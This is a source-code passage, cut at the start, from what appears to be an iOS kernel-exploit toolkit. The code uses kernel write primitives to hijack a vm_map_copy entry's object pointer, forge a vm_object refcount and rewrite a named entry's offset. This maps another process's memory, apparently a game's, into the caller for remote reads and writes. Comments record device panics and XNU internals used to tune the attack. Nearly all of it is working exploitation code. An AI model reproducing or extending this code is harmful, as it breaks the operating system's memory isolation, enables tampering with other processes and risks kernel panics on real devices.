    //
    // Hard constraint that follows: every primitive here writes 32 bytes.
    // early_kwrite64() is implemented on top of early_kwrite32bytes()
    // (kexploit/kexploit_opa334.m:502), so even an 8-byte store is widened to
    // 32 and hits the same bound check. On a 72-byte element the only safe
    // block offsets are 0x00 and 0x20 (0x20..0x40 <= 0x48). 0x40 would run to
    // 0x60 and panic again.
    // -------------------------------------------------------------------------

    // Read only 0x48 bytes: that is the whole element. Reading past it is
    // harmless for a zone bounds check but would pull in the next element and
    // make the DIAG below lie.
    struct vm_map_entry entry = {0};
    uint64_t v2Fe[8] = {0};
    if (isV2) {
        kreadbuf(nextAddr, v2Fe, sizeof(v2Fe));
    } else {
        kreadbuf(nextAddr, &entry, VME_ENTRY_ZONE_BYTES);
    }

    // Verify copy entry describes [0, copySize) before patching vme_object.
    {
        static int s_hijackBadRun = 0;
        static int s_hijackReported = 0;

        const uint64_t copySize = kread64(shmemVMCopyAddr + copySizeOff);
        const uint64_t gotStart = isV2 ? v2Fe[2] : (uint64_t)entry.links.start;
        const uint64_t gotEnd   = isV2 ? v2Fe[3] : (uint64_t)entry.links.end;

        // 0x4000 is what the device reports for this copy, but do not require
        // that specific number: the check is against the copy's own size, and
        // the copy's own size is what has to be true for the entry to be the
        // one belonging to this copy. Anything the kernel reports for the copy
        // and anything the entry says about itself has to agree, and both are
        // read a moment apart from the same live objects.
        const BOOL copySane = (copySize != 0 && (copySize & (PAGE_SIZE - 1)) == 0 &&
                               copySize <= 0x40000000ULL);
        const BOOL rangeMatches = (gotStart == 0 && gotEnd == copySize);

        if (!copySane || !rangeMatches) {
            vm_set_diag_fail("copy/entry start=0x%llx end=0x%llx copySize=0x%llx",
                             (unsigned long long)gotStart, (unsigned long long)gotEnd,
                             (unsigned long long)copySize);
            s_hijackBadRun++;
            if (!s_hijackReported || s_hijackBadRun == 1 || s_hijackBadRun % 8 == 0) {
                s_hijackReported = 1;
                NSLog(@"[DS] REFUSE hijack entry=0x%llx start=0x%llx end=0x%llx "
                      @"copy=0x%llx copySize=0x%llx run=%d",
                      (unsigned long long)nextAddr,
                      (unsigned long long)gotStart, (unsigned long long)gotEnd,
                      (unsigned long long)shmemVMCopyAddr,
                      (unsigned long long)copySize,
                      s_hijackBadRun);
            }
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) {
                mach_port_deallocate(mach_task_self_, memoryObject);
            }
            return shmem;
        }
        if (s_hijackBadRun) {
            // A good one clears the run, so the counter only ever measures
            // consecutive failures.
            s_hijackBadRun = 0;
        }
    }

    // A 72-byte DIAG hex dump used to live here, ungated, on every remap. It cost
    // 9 kreads -- 18 syscalls, since kreadbuf walks 8 bytes per call -- to build a
    // string, and the bytes it read were used by nothing else: `raw` was local to
    // the block. That is 18 of the ~116 syscalls a miss costs, spent on a log line
    // nobody reads twice.
    //
    // The layout question it was answering is answered, in the comments above: the
    // entry to patch is vm_map_copy_first_entry, not the copy itself, and the 7
    // device samples that established it are recorded there. If the layout ever
    // needs measuring again, gate it on a counter rather than restoring it
    // ungated -- a miss is not a rare event, it is what the cache does whenever
    // the working set moves.

    uint64_t origObjRaw = 0;
    uint32_t origOD = 0;
    uint64_t packedPointer = 0;
    struct VmPackingParams params = {0};

    if (isV2) {
        origObjRaw = v2Fe[5];
        uint64_t existingObj = terminus_canonicalize_ptr(origObjRaw);
        if (origObjRaw == 0 || (origObjRaw & 0x3FULL) != 0 || !is_kaddr_valid(existingObj) ||
            vm_is_v2_submap(existingObj)) {
            vm_set_diag_fail("v2 existing fe obj invalid raw=0x%llx", (unsigned long long)origObjRaw);
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
            return shmem;
        }
        uint64_t existingVoSz = kread64(existingObj + off_vm_object_vo_un1_vou_size);
        if (existingVoSz < PAGE_SIZE || existingVoSz > 0x200000000ULL) {
            vm_set_diag_fail("v2 fe obj size=0x%llx invalid obj=0x%llx",
                             (unsigned long long)existingVoSz, (unsigned long long)existingObj);
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
            return shmem;
        }
    } else {
        if (entry.vme_kernel_object || entry.is_sub_map) {
            printf("[DS][%s:%d] REJECT submap/kernel-object: addr=0x%llx submap=%d ko=%d\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)object->vmAddress,
                   (int)entry.is_sub_map, (int)entry.vme_kernel_object);
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) {
                mach_port_deallocate(mach_task_self_, memoryObject);
            }
            return shmem;
        }

        params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
        params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
        params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
        params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;

        origOD = (uint32_t)entry.vme_object_or_delta;
        uint64_t existingObj = vm_unpack_pointer((uint64_t)origOD, &params);
        if (!is_kaddr_valid(existingObj)) {
            vm_set_diag_fail("existing vmeObj invalid 0x%llx raw=0x%x",
                             (unsigned long long)existingObj, (unsigned)origOD);
            printf("[DS][%s:%d] REFUSE hijack: existing entry.vme_object invalid 0x%llx (raw=0x%x)\n",
                   __FUNCTION__, __LINE__, (unsigned long long)existingObj, (unsigned)origOD);
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
            return shmem;
        }
    }

    uint64_t cleanObjAddr = terminus_is_active() ? terminus_canonicalize_ptr(object->address) : object->address;
    if (!isV2) {
        packedPointer = vm_pack_pointer(cleanObjAddr, &params);
        uint64_t unpackedCheck = (packedPointer <= UINT32_MAX)
            ? vm_unpack_pointer((uint32_t)packedPointer, &params) : 0;
        if (packedPointer == 0 || packedPointer > UINT32_MAX || unpackedCheck != cleanObjAddr) {
            printf("[DS][%s:%d] REFUSE hijack: pack round-trip failed obj=0x%llx packed=0x%llx unpacked=0x%llx\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)cleanObjAddr,
                   (unsigned long long)packedPointer,
                   (unsigned long long)unpackedCheck);
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
            return shmem;
        }
    }

    const uint32_t NE_NONE = 0xFFFFFFFFu;
    uint32_t preOffAt = NE_NONE;
    {
        enum { NE_DUMP_BYTES = 0x30 };
        uint8_t ne[NE_DUMP_BYTES];
        kreadbuf(shmemNamedEntry, ne, sizeof(ne));
        const uint64_t neCopySize = kread64(shmemVMCopyAddr + copySizeOff);
        uint32_t sizeAt = NE_NONE;
        for (uint32_t off = 0x10; off <= 0x28; off += 8) {
            uint64_t v = 0;
            memcpy(&v, ne + off, sizeof(v));
            if (v == neCopySize) { sizeAt = off; break; }
        }
        preOffAt = (sizeAt == NE_NONE) ? NE_NONE : (sizeAt - 8);
    }
    if (preOffAt == NE_NONE || preOffAt + sizeof(uint64_t) > VNE_BLOCK_BYTES) {
        vm_set_diag_fail("ne offset miss preOffAt=0x%x ne0=%llx ne10=%llx ne18=%llx ne20=%llx",
                         (unsigned)preOffAt,
                         (unsigned long long)kread64(shmemNamedEntry + 0x00),
                         (unsigned long long)kread64(shmemNamedEntry + 0x10),
                         (unsigned long long)kread64(shmemNamedEntry + 0x18),
                         (unsigned long long)kread64(shmemNamedEntry + 0x20));
        static uint32_t s_preSkipLogged = 0;
        if (s_preSkipLogged < 4) {
            s_preSkipLogged++;
            NSLog(@"[DS] named_entry.offset not located pre-write (got 0x%x, block 0x%x) — aborting safely",
                  (unsigned)preOffAt, (unsigned)VNE_BLOCK_BYTES);
        }
        mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
        if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
        return shmem;
    }

    if (isV2 && vm_is_v2_submap(cleanObjAddr)) {
        vm_set_diag_fail("v2 refuse submap obj=0x%llx", (unsigned long long)cleanObjAddr);
        mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
        if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
        return shmem;
    }

    uint64_t liveSize = 0;
    uint32_t refCount = 0;
    BOOL bumpedRef = NO;
    for (int bumpTry = 0; bumpTry < 4; bumpTry++) {
        liveSize = kread64(object->address + off_vm_object_vo_un1_vou_size);
        refCount = kread32(object->address + off_vm_object_ref_count);
        if (liveSize < PAGE_SIZE || liveSize > 0x200000000ULL ||
            pageObjectOffset >= liveSize ||
            (liveSize - pageObjectOffset) < PAGE_SIZE ||
            refCount == 0 || refCount > 0x00100000u) {
            vm_set_diag_fail("obj liveSize=0x%llx refCount=%u off=0x%llx",
                             (unsigned long long)liveSize, refCount, (unsigned long long)pageObjectOffset);
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) {
                mach_port_deallocate(mach_task_self_, memoryObject);
            }
            return shmem;
        }
        if (kwrite32_expected(object->address + off_vm_object_ref_count, refCount, refCount + 1)) {
            refCount = refCount + 1;
            bumpedRef = YES;
            break;
        }
    }
    if (!bumpedRef) {
        vm_set_diag_fail("refCount cas failed obj=0x%llx rc=%u",
                         (unsigned long long)object->address, refCount);
        mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
        if (MACH_PORT_VALID(memoryObject)) {
            mach_port_deallocate(mach_task_self_, memoryObject);
        }
        return shmem;
    }

    // PATCH GRANULARITY, NOT OFFSET. One variable changed this round: how many
    // bytes go into the element. Offsets are untouched.
    //
    // vme_object_or_delta lives at 0x38, i.e. inside the 0x20..0x40 block, so
    // it is the one field that can be written safely on a 72-byte element.
    // vme_offset at 0x40 would need bytes 0x40..0x48 which is exactly the
    // element end -- legal only for a sub-32-byte store, and we have no such
    // primitive, so it is left alone and measured by the DIAG above instead.
    //
    // FALSIFIABLE PREDICTION
    //   right: no panic; and if the DIAG prints vme_offset=0x0 then the
    //          backing entry already pointed at page 0 of its object, the
    //          hijack was purely the object pointer being wrong, and the
    //          remap should now work (strlen returns the real length,
    //          objc_getClass non-zero).
    //   wrong: no panic but strlen still 0 -> the hijacked entry is not the one
    //          XNU walks; the raw= dump plus vme_offset tells us where to go.
    //   still panics: 0x48 is not the vm_map_copy size after all, and the
    //          bound check is coming from a different writer entirely.
    // Exclusive: concurrent writes raced XNU's non-sleepable RW lock -> panic
    // "Taking non-sleepable RW lock with preemption enabled".
    //
    // The lock is NOT taken here. vm_create_shmem_with_object() takes
    // g_vmRemapLock before calling us, and g_vmRemapLock is a plain
    // PTHREAD_MUTEX_INITIALIZER, i.e. NOT recursive, so a second lock in this
    // body self-deadlocks the calling thread on the very first remap. Those two
    // lines shipped in 9b540f48. Device evidence, 2026-09-26 11:14, app pid 626:
    //   thread 15763 main,    GameTargetModuleBase -> ds_attach
    //                               -> vm_map_remote_page -> here
    //   thread 15769 utility,  SBoardStartOverlay -> init_remote_call -> remote_read
    //                               -> get_shmem_for_page -> vm_map_remote_page -> here
    // both parked in __psynch_mutexwait on mutex 0x102514280, and the stackshot
    // reports it "owned by thread 15763" -- the recursive-lock signature. Because
    // this lock is the first thing on the path, the DIAG below never ran and the
    // whole remap primitive was untested on every build up to 9b540f48.

    if (isV2) {
        const uint64_t v2ObjOff = 0x28ULL;
        kwrite64(nextAddr + v2ObjOff, cleanObjAddr);
        uint64_t checkPtr = kread_ptr(nextAddr + v2ObjOff);
        if (checkPtr != cleanObjAddr) {
            vm_set_diag_fail("v2 obj write mismatch got=0x%llx want=0x%llx",
                             (unsigned long long)checkPtr, (unsigned long long)cleanObjAddr);
            vm_rollback_refcount(object->address, &bumpedRef);
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) {
                mach_port_deallocate(mach_task_self_, memoryObject);
                memoryObject = MACH_PORT_NULL;
            }
            return shmem;
        }
    } else {
        const uint64_t odOff = offsetof(struct vm_map_entry, vme_object_or_delta);
        const uint32_t newOD = (uint32_t)packedPointer;
        if (terminus_is_active()) {
            kwrite32(nextAddr + odOff, newOD);
        } else {
            uint8_t blk[EARLY_KRW_LENGTH];
            kreadbuf(nextAddr + VME_BLOCK_HI, blk, sizeof(blk));
            memcpy(blk + (odOff - VME_BLOCK_HI), &newOD, sizeof(newOD));
            early_kwrite32bytes(nextAddr + VME_BLOCK_HI, blk);
        }

        uint32_t check = 0;
        kreadbuf(nextAddr + odOff, &check, sizeof(check));
        if (check != newOD) {
            vm_rollback_refcount(object->address, &bumpedRef);
            mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
            if (MACH_PORT_VALID(memoryObject)) {
                mach_port_deallocate(mach_task_self_, memoryObject);
                memoryObject = MACH_PORT_NULL;
            }
            return shmem;
        }
    }

    // ---------------------------------------------------------------------
    // NAMED-ENTRY OFFSET -- the half of the hijack that was missing.
    //
    // For a memory entry, XNU does NOT take the vm_object offset from the
    // copy's .offset and does NOT take it from the entry's vme_offset. It
    // takes it from vm_named_entry.offset. osfmk/vm/vm_map.c, the named-entry
    // path of mach_vm_map:
    //
    //   4262  if (named_entry->size < (offset + initial_size))
    //             return KERN_INVALID_ARGUMENT;   // caller's offset ONLY
    //   4285  offset = offset + named_entry->offset;
    //   4760  object = vm_named_entry_to_vm_object(named_entry);
    //          -> VME_OBJECT(vm_map_copy_first_entry(named_entry->backing.copy))
    //   ...   vm_map_enter(target_map, &map_addr, map_size, mask, flags,
    //                      object, offset, ...)
    //
    // So the memory entry resolves to exactly two hijacked values:
    //   the object  = VME_OBJECT(copy_entry)      (the write above)
    //   the offset  = named_entry->offset + our file_offset
    //
    // The object half has been landing and MATCHing since 03ac21b5, and the
    // target still could not see a single byte: with offset pinned at 0 every
    // mapping landed on byte 0 of the target's vm_object, so remote_write
    // scribbled on the head of the heap and strlen() on an untouched page
    // returned 0. wantOff in the DIAG above was non-zero on almost every call
    // (0x1808000, 0x1854000, 0x1870000, 0xbf44000, 0x97c000) which is the
    // direct evidence: that value is the offset that was needed and was lost.
    //
    // Located by value, not hardcoded. mach_make_memory_entry_64() built this
    // entry with offset = 0, so .size is the one 8-byte field equal to the
    // copy's .size and .offset is the word right before it. That way the run
    // proves the layout in its own log, and if the layout is not what we
    // think the write is skipped instead of landing somewhere guessed.
    //
    // vme_offset at entry+0x40 is still NOT written and cannot be:
    // sizeof(struct vm_map_entry) is 0x50, every writer here is fixed at 32
    // bytes (early_kwrite32bytes is one setsockopt of EARLY_KRW_LENGTH), and
    // 0x40 + 0x20 = 0x60 > 0x50 would panic on the zone bound check exactly
    // like 9b540f48 did. It does not need to be written -- 4285 shows XNU
    // never reads it on this path.
    // ---------------------------------------------------------------------
    {
        const uint32_t offAt = preOffAt;
        const uint64_t newOffset = pageObjectOffset;
        if (terminus_is_active()) {
            kwrite64(shmemNamedEntry + offAt, newOffset);
        } else {
            uint8_t blk[EARLY_KRW_LENGTH];
            kreadbuf(shmemNamedEntry, blk, sizeof(blk));
            memcpy(blk + offAt, &newOffset, sizeof(newOffset));
            early_kwrite32bytes(shmemNamedEntry, blk);
        }
    }

    // No unlock here: g_vmRemapLock is owned by vm_create_shmem_with_object(),
    // which releases it once we return.

    mach_vm_address_t mappedAddr = 0;
    vm_prot_t curProt = VM_PROT_READ | VM_PROT_WRITE | VM_PROT_IS_MASK;
    vm_prot_t maxProt = VM_PROT_READ | VM_PROT_WRITE | VM_PROT_IS_MASK;

    // Named entry is one page → map offset must be 0.
    ret = mach_vm_map(mach_task_self_, &mappedAddr, PAGE_SIZE, 0,
                       VM_FLAGS_ANYWHERE, memoryObject,
                       0,
                       FALSE, curProt, maxProt, VM_INHERIT_NONE);
    if (ret != KERN_SUCCESS) {
        vm_set_diag_fail("mach_vm_map failed kr=0x%x (%s)", ret, mach_error_string(ret));
        printf("[DS][%s:%d] mach_vm_map failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mappedAddr = 0;
        // Restore original vme_object BEFORE tearing down memoryObject
        // and rolling back the manual refCount bump, so XNU doesn't double-drop
        // object->address.
        if (isV2) {
            kwrite64(nextAddr + 0x28ULL, origObjRaw);
        } else {
            const uint64_t odOff = offsetof(struct vm_map_entry, vme_object_or_delta);
            if (terminus_is_active()) {
                kwrite32(nextAddr + odOff, origOD);
            } else {
                uint8_t blk[EARLY_KRW_LENGTH];
                kreadbuf(nextAddr + VME_BLOCK_HI, blk, sizeof(blk));
                memcpy(blk + (odOff - VME_BLOCK_HI), &origOD, sizeof(origOD));
                early_kwrite32bytes(nextAddr + VME_BLOCK_HI, blk);
            }
        }
        if (MACH_PORT_VALID(memoryObject)) {
            mach_port_deallocate(mach_task_self_, memoryObject);
            memoryObject = MACH_PORT_NULL;
        }
        // Undo the manual ref bump — otherwise target keeps a phantom reference
        // and later hits vm_page_validate_no_references panic.
        vm_rollback_refcount(object->address, &bumpedRef);
    }
    (void)bumpedRef;

    ret = mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
    if (ret != KERN_SUCCESS)
        printf("[DS][%s:%d] mach_vm_deallocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));

    shmem.port          = (uint64_t)memoryObject;
    shmem.remoteAddress = object->vmAddress;
    shmem.localAddress  = (uint64_t)mappedAddr;
    shmem.used          = (mappedAddr != 0);

    return shmem;
}

struct VMShmem vm_create_shmem_with_object(struct VMObject *object)
{
    pthread_mutex_lock(&g_vmRemapLock);
    struct VMShmem shmem = vm_create_shmem_with_object_locked(object);
    pthread_mutex_unlock(&g_vmRemapLock);
    return shmem;
}

struct VMShmem vm_map_remote_page(uint64_t vmMap, uint64_t address)
{
    g_vmLastFail[0] = '\0';
    struct VMShmem shmem = {0};
    struct VMObject vmObject = vm_get_object(vmMap, address);
    if (!vmObject.address)
    {
        // Same reasoning as the no-entry case above, and this one fires from the
        // same moment: a lookup for a page the game has already torn down. It was
        // the loudest line in the file, once per failed miss, for as long as the
        // stale pointers kept being followed.
        static uint32_t s_noObjLogged = 0;
        if (s_noObjLogged < 4) {
            s_noObjLogged++;
            NSLog(@"[DS] vm_map_remote_page: no object for addr=0x%llx "
                  @"(further ones suppressed)",
                  (unsigned long long)address);
        }
        return shmem;
    }

    return vm_create_shmem_with_object(&vmObject);
}

struct VMShmem vm_map_remote_page_with_hint(uint64_t vmMap, uint64_t address,
                                            uint64_t knownEntry,
                                            uint64_t expectedStart,
                                            uint64_t expectedEnd)
{
    if (is_kaddr_valid(knownEntry) && expectedEnd > expectedStart &&
        address >= expectedStart && address < expectedEnd) {
        struct VMObject vmObject = vm_get_object_impl(0, address, knownEntry, expectedStart, expectedEnd);
        if (vmObject.address) {
            return vm_create_shmem_with_object(&vmObject);
        }
    }
    return vm_map_remote_page(vmMap, address);
}
